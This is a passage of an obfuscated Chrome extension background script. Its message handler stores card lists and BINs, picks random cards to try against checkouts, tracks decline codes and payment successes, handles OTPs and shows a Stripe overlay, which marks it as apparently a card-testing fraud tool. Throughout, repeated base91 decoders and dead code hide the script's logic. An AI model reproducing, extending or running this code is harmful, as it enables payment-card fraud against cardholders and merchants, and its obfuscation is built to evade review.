             * SUMMARY: Runs a block of module logic. Takes one argument (paymentagentremove). Returns computed values.
             */
            (paymentagentremove) => {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
               */
              function callbackFnBackup(callArgumentBackup) {
                var base91Alphabet =
                    '&GmnAlVgspkWT52i_"hy9a3*wI4c)J%DU]/(e7!X}BN$bF?K0;8{`[EqYzQ.+P~^C=OMS|@oHZvL>f<u,6r#xtR:j1d',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentAgain,
                  loopCounterVariant,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentBackup || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentAgain = 0;
                loopCounterVariant = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentAgain |= lastValue << loopCounterVariant;
                    loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentAgain & 255);
                      callArgumentAgain >>= 8;
                      loopCounterVariant -= 8;
                    } while (loopCounterVariant > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              callback({
                ["enabled"]: paymentagentremove.paymentAgentRemove || false,
              });
            },
          );
          return true;
        case "get_card":
          loadFromLocalStoreCardmode(event, tab, callback);
          return true;
        case "send_otp":
          issueHttpRequest(event, callback);
          return true;
        case "verify_otp":
          issueHttpRequestAlt(event, callback);
          return true;
        case "GET_BILLING_NAME":
          {
            computedNumber = [callback];
            new oAanbjn("JwCZWE", "TxnLjrmeO9", "8AN4eLGiRG").yLv52Hb6rp;
          }
          return true;
        case "set_bin":
          keywordTag = event.bins.join("\n");
          const binsMap = event.bins;
          chrome.storage.local.set(
            {
              ["bins"]: binsMap,
            },
            /*
             * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Returns computed values.
             */
            () => {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
               */
              function callbackFnBackup(callArgumentBackup) {
                var base91Alphabet =
                    '$AWiKNpm/>&"B1Cy2D#lj<x*(EP3,t`[T+;_Mfr@8SZa=vJduh?|weY9FR)~gQ{z]G7Xsn:4c0qLbI5O.%6!UVk}oH^',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentAgain,
                  loopCounterVariant,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentBackup || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentAgain = 0;
                loopCounterVariant = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentAgain |= lastValue << loopCounterVariant;
                    loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentAgain & 255);
                      callArgumentAgain >>= 8;
                      loopCounterVariant -= 8;
                    } while (loopCounterVariant > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              computedNumber = [keywordTag, emptyList];
              new oAanbjn("PPx9wy", "TxnLjrmeO9", "8AN4eLGiRG").yLv52Hb6rp;
              chrome.tabs.query(
                {},
                /*
                 * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (items). Returns computed values.
                 */
                (items) => {
                  items.forEach(
                    /*
                     * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (callArgumentBackup). Returns computed values.
                     */
                    (callArgumentBackup) => {
                      /*
                       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
                       */
                      function forEachAction(callArgumentAgain) {
                        var base91Alphabet =
                            'c*HiDtr{;>W.=40A<Nu9Kg#j5eL3_PQF`pBUw,I]q7E}C/Jd8$)^G(1RZzx:!"~mMYsTSohV[O+6f@alk|2?%nX&vby',
                          encodedText,
                          encodedLength,
                          outputBytes,
                          callArgumentMore,
                          loopCounterVariant,
                          lastValue,
                          charIndex;
                        encodedText = "" + (callArgumentAgain || "");
                        encodedLength = encodedText.length;
                        outputBytes = [];
                        callArgumentMore = 0;
                        loopCounterVariant = 0;
                        lastValue = -1;
                        for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                          var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                          if (indexofMap === -1) continue;
                          if (lastValue < 0) {
                            lastValue = indexofMap;
                          } else {
                            lastValue += indexofMap * 91;
                            callArgumentMore |= lastValue << loopCounterVariant;
                            loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                            do {
                              outputBytes.push(callArgumentMore & 255);
                              callArgumentMore >>= 8;
                              loopCounterVariant -= 8;
                            } while (loopCounterVariant > 7);
                            lastValue = -1;
                          }
                        }
                        if (lastValue > -1) {
                          outputBytes.push((callArgumentMore | (lastValue << loopCounterVariant)) & 255);
                        }
                        return callbackFnNext(outputBytes);
                      }
                      /*
                       * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                       */
                      function getDecodedString(decodeFn) {
                        if (typeof decodedStringCache[decodeFn] === "undefined") {
                          return (decodedStringCache[decodeFn] = forEachAction(stringList[decodeFn]));
                        }
                        return decodedStringCache[decodeFn];
                      }
                      chrome.tabs.sendMessage(callArgumentBackup.id, {
                        ["type"]: "BIN_UPDATED",
                        ["bins"]: binsMap,
                      });
                    },
                  );
                },
              );
              callback({
                ["status"]: "success",
              });
            },
          );
          return true;
        case "set_cardList":
          sendRuntimeMessage(event, callback);
          return true;
        case "PAYMENT_DECLINED":
          callbackFnThird(event, callback);
          return true;
        case "PAYMENT_SUCCESS_DATA":
          {
            callbackFnFourth(event.paymentInfo, tab.tab ? tab.tab.id : null);
            callback({
              ["status"]: "Payment success data handled in background.js",
            });
          }
          return true;
        case "PAYMENT_SUCCESS":
          {
            callbackFnFifth(tab.tab ? tab.tab.id : null, event.paymentInfo);
            callback({
              ["status"]: "Payment success handled in background.js",
            });
          }
          return true;
        case "CAPTURE_SCREENSHOT":
          if (tab.tab && tab.tab.id) {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
             */
            function addedListenerHandlerVariant(callArgumentBackup) {
              var base91Alphabet =
                  'n.EGXVBDigl5YWrA9[RHu&xj2+|~yp*FOSfkT}`0;JP%<UL3h]#7ca,v:1e8">z^?C_M=IQwmK)4tsdN/{Zb6q!o$(@',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentAgain,
                loopCounterVariant,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentBackup || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentAgain = 0;
              loopCounterVariant = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentAgain |= lastValue << loopCounterVariant;
                  loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentAgain & 255);
                    callArgumentAgain >>= 8;
                    loopCounterVariant -= 8;
                  } while (loopCounterVariant > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = addedListenerHandlerVariant(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            loadFromLocalStoreScreenshotnameformat(tab.tab.id)
              .then(() => {
                callback({
                  ["success"]: true,
                });
              })
              .catch(
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (message). Returns computed values.
                 */
                (message) => {
                  /*
                   * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
                   */
                  function rejectionHandler(callArgumentBackup) {
                    var base91Alphabet =
                        'cUr*.o$!qS:v3V+O4bug6jCwQ2G=^(/n1_yD,W"FR&P;Zt0e{d@?T<~x5XIKEfz7s8}[BA`a|YM]N9)i#%k>hmHlpJL',
                      encodedText,
                      encodedLength,
                      outputBytes,
                      callArgumentAgain,
                      loopCounterVariant,
                      lastValue,
                      charIndex;
                    encodedText = "" + (callArgumentBackup || "");
                    encodedLength = encodedText.length;
                    outputBytes = [];
                    callArgumentAgain = 0;
                    loopCounterVariant = 0;
                    lastValue = -1;
                    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                      var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                      if (indexofMap === -1) continue;
                      if (lastValue < 0) {
                        lastValue = indexofMap;
                      } else {
                        lastValue += indexofMap * 91;
                        callArgumentAgain |= lastValue << loopCounterVariant;
                        loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                        do {
                          outputBytes.push(callArgumentAgain & 255);
                          callArgumentAgain >>= 8;
                          loopCounterVariant -= 8;
                        } while (loopCounterVariant > 7);
                        lastValue = -1;
                      }
                    }
                    if (lastValue > -1) {
                      outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
                    }
                    return callbackFnNext(outputBytes);
                  }
                  /*
                   * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                   */
                  function getDecodedString(decodeFn) {
                    if (typeof decodedStringCache[decodeFn] === "undefined") {
                      return (decodedStringCache[decodeFn] = rejectionHandler(stringList[decodeFn]));
                    }
                    return decodedStringCache[decodeFn];
                  }
                  console.error("Screenshot error:", message);
                  callback({
                    ["success"]: false,
                    ["error"]: message.message,
                  });
                },
              );
            return true;
          }
          callback({
            ["success"]: false,
            ["error"]: "Invalid tab ID",
          });
          return true;
        case "CHECK_BUSINESS_URL_BIN":
          if (!event.businessUrl) {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
             */
            function addedListenerHandlerVariant(callArgumentBackup) {
              var base91Alphabet =
                  'LP03<|`@9?=AdBM[^huDc%Io*{TVN&]~Sba)+1Rkip6_>mGFY"vCEHjQ4Zg,}7Os:;Ktwelz.nq!r52U#y/Jf8XxW$(',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentAgain,
                loopCounterVariant,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentBackup || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentAgain = 0;
              loopCounterVariant = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentAgain |= lastValue << loopCounterVariant;
                  loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentAgain & 255);
                    callArgumentAgain >>= 8;
                    loopCounterVariant -= 8;
                  } while (loopCounterVariant > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = addedListenerHandlerVariant(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            if ("fBSNpSn" in helper) {
              helper();
            }
            function helper() {}
            console.error("[BIN CHECK] Missing businessUrl in CHECK_BUSINESS_URL_BIN message");
            callback({
              ["error"]: "Missing businessUrl parameter",
            });
            return true;
          }
          if (!tab.tab || !tab.tab.id) {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
             */
            function _WByKlE(callArgumentBackup) {
              var base91Alphabet =
                  'GFbXmqCSHQlJrA)4aNWu[UzMRV~PBj0e7Ktf:x(D"Z2O}vp5E+]idnhsY9y@L!kcgTo,#&%/<$;|86{_*>`?31=.^wI',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentAgain,
                loopCounterVariant,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentBackup || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentAgain = 0;
              loopCounterVariant = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentAgain |= lastValue << loopCounterVariant;
                  loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentAgain & 255);
                    callArgumentAgain >>= 8;
                    loopCounterVariant -= 8;
                  } while (loopCounterVariant > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = _WByKlE(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            console.error("[BIN CHECK] Missing tab ID in CHECK_BUSINESS_URL_BIN message");
            callback({
              ["error"]: "Missing tab ID",
            });
            return true;
          }
          {
            sendTabMessageBusinessurl(event.businessUrl, tab.tab.id);
            callback({
              ["status"]: "Checking business URL bin",
            });
          }
          return true;
        case "SET_TEMP_BIN":
          const loopCounterNext = event.businessUrl
            .toLowerCase()
            .replace(new RegExp("^https?:\\/\\/(www\\.)?", ""), "")
            .replace(new RegExp("\\/$", ""), "");
          {
            mapInstanceAlt.set(loopCounterNext, event.bin);
            chrome.storage.local.get(
              ["bins"],
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (bins).
               */
              (bins) => {
                const binsMap = bins.bins ? bins.bins[0] : null;
                if (binsMap) {
                  mapInstanceAlt.set("" + loopCounterNext + "_original", binsMap);
                }
              },
            );
          }
          break;
        case "GET_BIN":
          const callArgumentFifth = event.businessUrl
            .toLowerCase()
            .replace(new RegExp("^https?:\\/\\/(www\\.)?", ""), "")
            .replace(new RegExp("\\/$", ""), "");
          if (mapInstanceAlt.has(callArgumentFifth)) {
            callback({
              ["bin"]: mapInstanceAlt.get(callArgumentFifth),
            });
          } else {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
             */
            function addedListenerHandlerVariant(callArgumentBackup) {
              var base91Alphabet =
                  '[%~y8zKIn5OgC:J#>D9!uG@NHWjFsock`lf_t);VSPbQ,vTL1mU3MBw+&}r(0|$eA]a"Xp^R=/{qdE?.47xhY2i<6*Z',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentAgain,
                loopCounterVariant,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentBackup || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentAgain = 0;
              loopCounterVariant = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentAgain |= lastValue << loopCounterVariant;
                  loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentAgain & 255);
                    callArgumentAgain >>= 8;
                    loopCounterVariant -= 8;
                  } while (loopCounterVariant > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = addedListenerHandlerVariant(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            if ("kJDRx1" in helper) {
              buildValFloor();
            }
            /*
             * SUMMARY: Runs a block of module logic. Returns a result.
             */
            function buildValFloor() {
              var callArgumentBackup;
              function helper() {}
              /*
               * SUMMARY: Runs a block of module logic. Takes 2 arguments (callArgumentAgain, arg_2_10). Returns a result.
               */
              callArgumentBackup = function (callArgumentAgain, arg_2_10) {
                var loopCounterVariant = 0,
                  joinedTextAlt,
                  helperInstance,
                  next,
                  buildValNext,
                  localStateNext;
                joinedTextAlt = 0;
                helperInstance = new helper(0);
                next = helperInstance;
                buildValNext = callArgumentAgain;
                localStateNext = arg_2_10;
                while (buildValNext !== null || localStateNext !== null) {
                  joinedTextAlt =
                    (buildValNext ? buildValNext.val : 0) +
                    (localStateNext ? localStateNext.val : 0) +
                    loopCounterVariant;
                  /* 10 => decimal radix */
                  loopCounterVariant = Math.floor(joinedTextAlt / 10);
                  next.next = new helper(joinedTextAlt % 10);
                  next = next.next;
                  buildValNext = buildValNext ? buildValNext.next : null;
                  localStateNext = localStateNext ? localStateNext.next : null;
                }
                if (loopCounterVariant) next.next = new helper(loopCounterVariant);
                return helperInstance.next;
              };
              console.log(callArgumentBackup);
            }
            chrome.storage.local.get(
              ["bins"],
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (bins). Returns computed values.
               */
              (bins) => {
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
                 */
                function callbackFnBackup(callArgumentBackup) {
                  var base91Alphabet =
                      '<v~#^y*/4SgihGqR[=;j)s.MF"1|Xk629H_zBNV3bP&x!wIu]?Qnm%Dl7,`(AWoec+t@rJd{UYa:>05TKZpOEf$8LC}',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    callArgumentAgain,
                    loopCounterVariant,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentBackup || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  callArgumentAgain = 0;
                  loopCounterVariant = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (indexofMap === -1) continue;
                    if (lastValue < 0) {
                      lastValue = indexofMap;
                    } else {
                      lastValue += indexofMap * 91;
                      callArgumentAgain |= lastValue << loopCounterVariant;
                      loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(callArgumentAgain & 255);
                        callArgumentAgain >>= 8;
                        loopCounterVariant -= 8;
                      } while (loopCounterVariant > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
                  }
                  return callbackFnNext(outputBytes);
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                 */
                function getDecodedString(decodeFn) {
                  if (typeof decodedStringCache[decodeFn] === "undefined") {
                    return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
                  }
                  return decodedStringCache[decodeFn];
                }
                callback({
                  ["bin"]: bins.bins ? bins.bins[0] : null,
                });
              },
            );
          }
          return true;
        case "USE_DEFAULT_BIN":
          const tabMap = tab.tab ? tab.tab.id : null;
          if (tabMap) {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
             */
            function addedListenerHandlerVariant(callArgumentBackup) {
              var base91Alphabet =
                  'u!v&w3%]zy6e|E<1@F$Ur;o+Q[,IWJaT2N~A8MSqb)PXgl#i"Dx_BjnZm`RCpckKGt:>f40=/^?h.d*5V({7HLO9s}Y',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentAgain,
                loopCounterVariant,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentBackup || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentAgain = 0;
              loopCounterVariant = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentAgain |= lastValue << loopCounterVariant;
                  loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentAgain & 255);
                    callArgumentAgain >>= 8;
                    loopCounterVariant -= 8;
                  } while (loopCounterVariant > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = addedListenerHandlerVariant(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            let getMap = map.get(tabMap) || {};
            getMap.useDefaultBin = true;
            getMap.binChoice = "default";
            map.set(tabMap, getMap);
            callback({
              ["status"]: "Using default BIN",
            });
          }
          return true;
        case "USE_TEMP_BIN":
          const callArgumentOther = tab.tab ? tab.tab.id : null;
          if (callArgumentOther && event.bin && event.businessUrl) {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
             */
            function addedListenerHandlerVariant(callArgumentBackup) {
              var base91Alphabet =
                  'EQWkHemuO{@j>NxX)9DzbZpKlv.]oT<+chtwJ~4d7gn"U&iS;I|f=#Yr1RC:*3s%`B!A,[}(8aPM_F$VGL/?2y05^q6',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentAgain,
                loopCounterVariant,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentBackup || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentAgain = 0;
              loopCounterVariant = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentAgain |= lastValue << loopCounterVariant;
                  loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentAgain & 255);
                    callArgumentAgain >>= 8;
                    loopCounterVariant -= 8;
                  } while (loopCounterVariant > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = addedListenerHandlerVariant(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            let getMap = map.get(callArgumentOther) || {};
            event.businessUrl
              .toLowerCase()
              .replace(new RegExp("^https?:\\/\\/(www\\.)?", ""), "")
              .replace(new RegExp("\\/$", ""), "");
            getMap.useDefaultBin = false;
            getMap.binChoice = "temp";
            getMap.tempBin = event.bin;
            map.set(callArgumentOther, getMap);
            callback({
              ["status"]: "Using temp BIN",
            });
          }
          return true;
        case "get_random_card":
          chrome.storage.local.get(
            ["cardList"],
            /*
             * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (cardlist). Returns computed values.
             */
            (cardlist) => {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
               */
              function callbackFnBackup(callArgumentBackup) {
                var base91Alphabet =
                    '?BUrAObYZXSE*0HNcT{itsJakofI<x>9`4z3G&P5pLl"7],CW%v[1!2;=nV^~+:jDu/(q6@#Kewy8}d.)M|QRg$Fhm_',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentAgain,
                  loopCounterVariant,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentBackup || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentAgain = 0;
                loopCounterVariant = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentAgain |= lastValue << loopCounterVariant;
                    loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentAgain & 255);
                      callArgumentAgain >>= 8;
                      loopCounterVariant -= 8;
                    } while (loopCounterVariant > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              const cardlistMap = cardlist.cardList || [],
                statusMap = sendRuntimeMessageAlt(cardlistMap);
              if (statusMap.status === "error") {
                chrome.tabs.sendMessage(tab.tab.id, {
                  ["type"]: "NO_MORE_CARDS",
                });
              }
              callback(statusMap);
            },
          );
          return true;
        case "SHOW_STRIPE_OVERLAY":
          chrome.tabs.sendMessage(tab.tab.id, {
            ["type"]: "SHOW_STRIPE_OVERLAY",
            ["url"]: event.url,
          });
          return true;
        case "CARD_BEING_TRIED":
          if (event.card && tab.tab && tab.tab.id) {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
             */
            function addedListenerHandlerVariant(callArgumentBackup) {
              var base91Alphabet =
                  'zYoAHISBQXE>1!pO2Z@W%)MfwyVgJ9Cv$7GxPmU.hn,["rR0DKF4e=~<`daqN}#+tcuT];3|:5j(s6l*_L8{^i&b?/k',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentAgain,
                loopCounterVariant,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentBackup || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentAgain = 0;
              loopCounterVariant = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentAgain |= lastValue << loopCounterVariant;
                  loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentAgain & 255);
                    callArgumentAgain >>= 8;
                    loopCounterVariant -= 8;
                  } while (loopCounterVariant > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = addedListenerHandlerVariant(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            let getMap = map.get(tab.tab.id) || {};
            getMap.cardDetails = event.card;
            map.set(tab.tab.id, getMap);
            callback({
              ["status"]: "Card details stored",
            });
          }
          return true;
        case "DECLINE_CODE":
          if (event.code && tab.tab && tab.tab.id) {
            callback({
              ["status"]: "Decline code received",
            });
          }
          return true;
        default:
          console.log("Background: Unhandled message type:", event.type);
          return false;
      }
    } catch (caughtError) {
      console.error("Error handling message:", caughtError);
      try {
        callback({
          ["error"]: "Internal error occurred",
        });
      } catch (caughtErrorAlt) {
        console.error("Error sending response:", caughtErrorAlt);
      }
      return true;
    }
  },
); // ── function: data: "status", "Telegram ID not provided" ──
/*
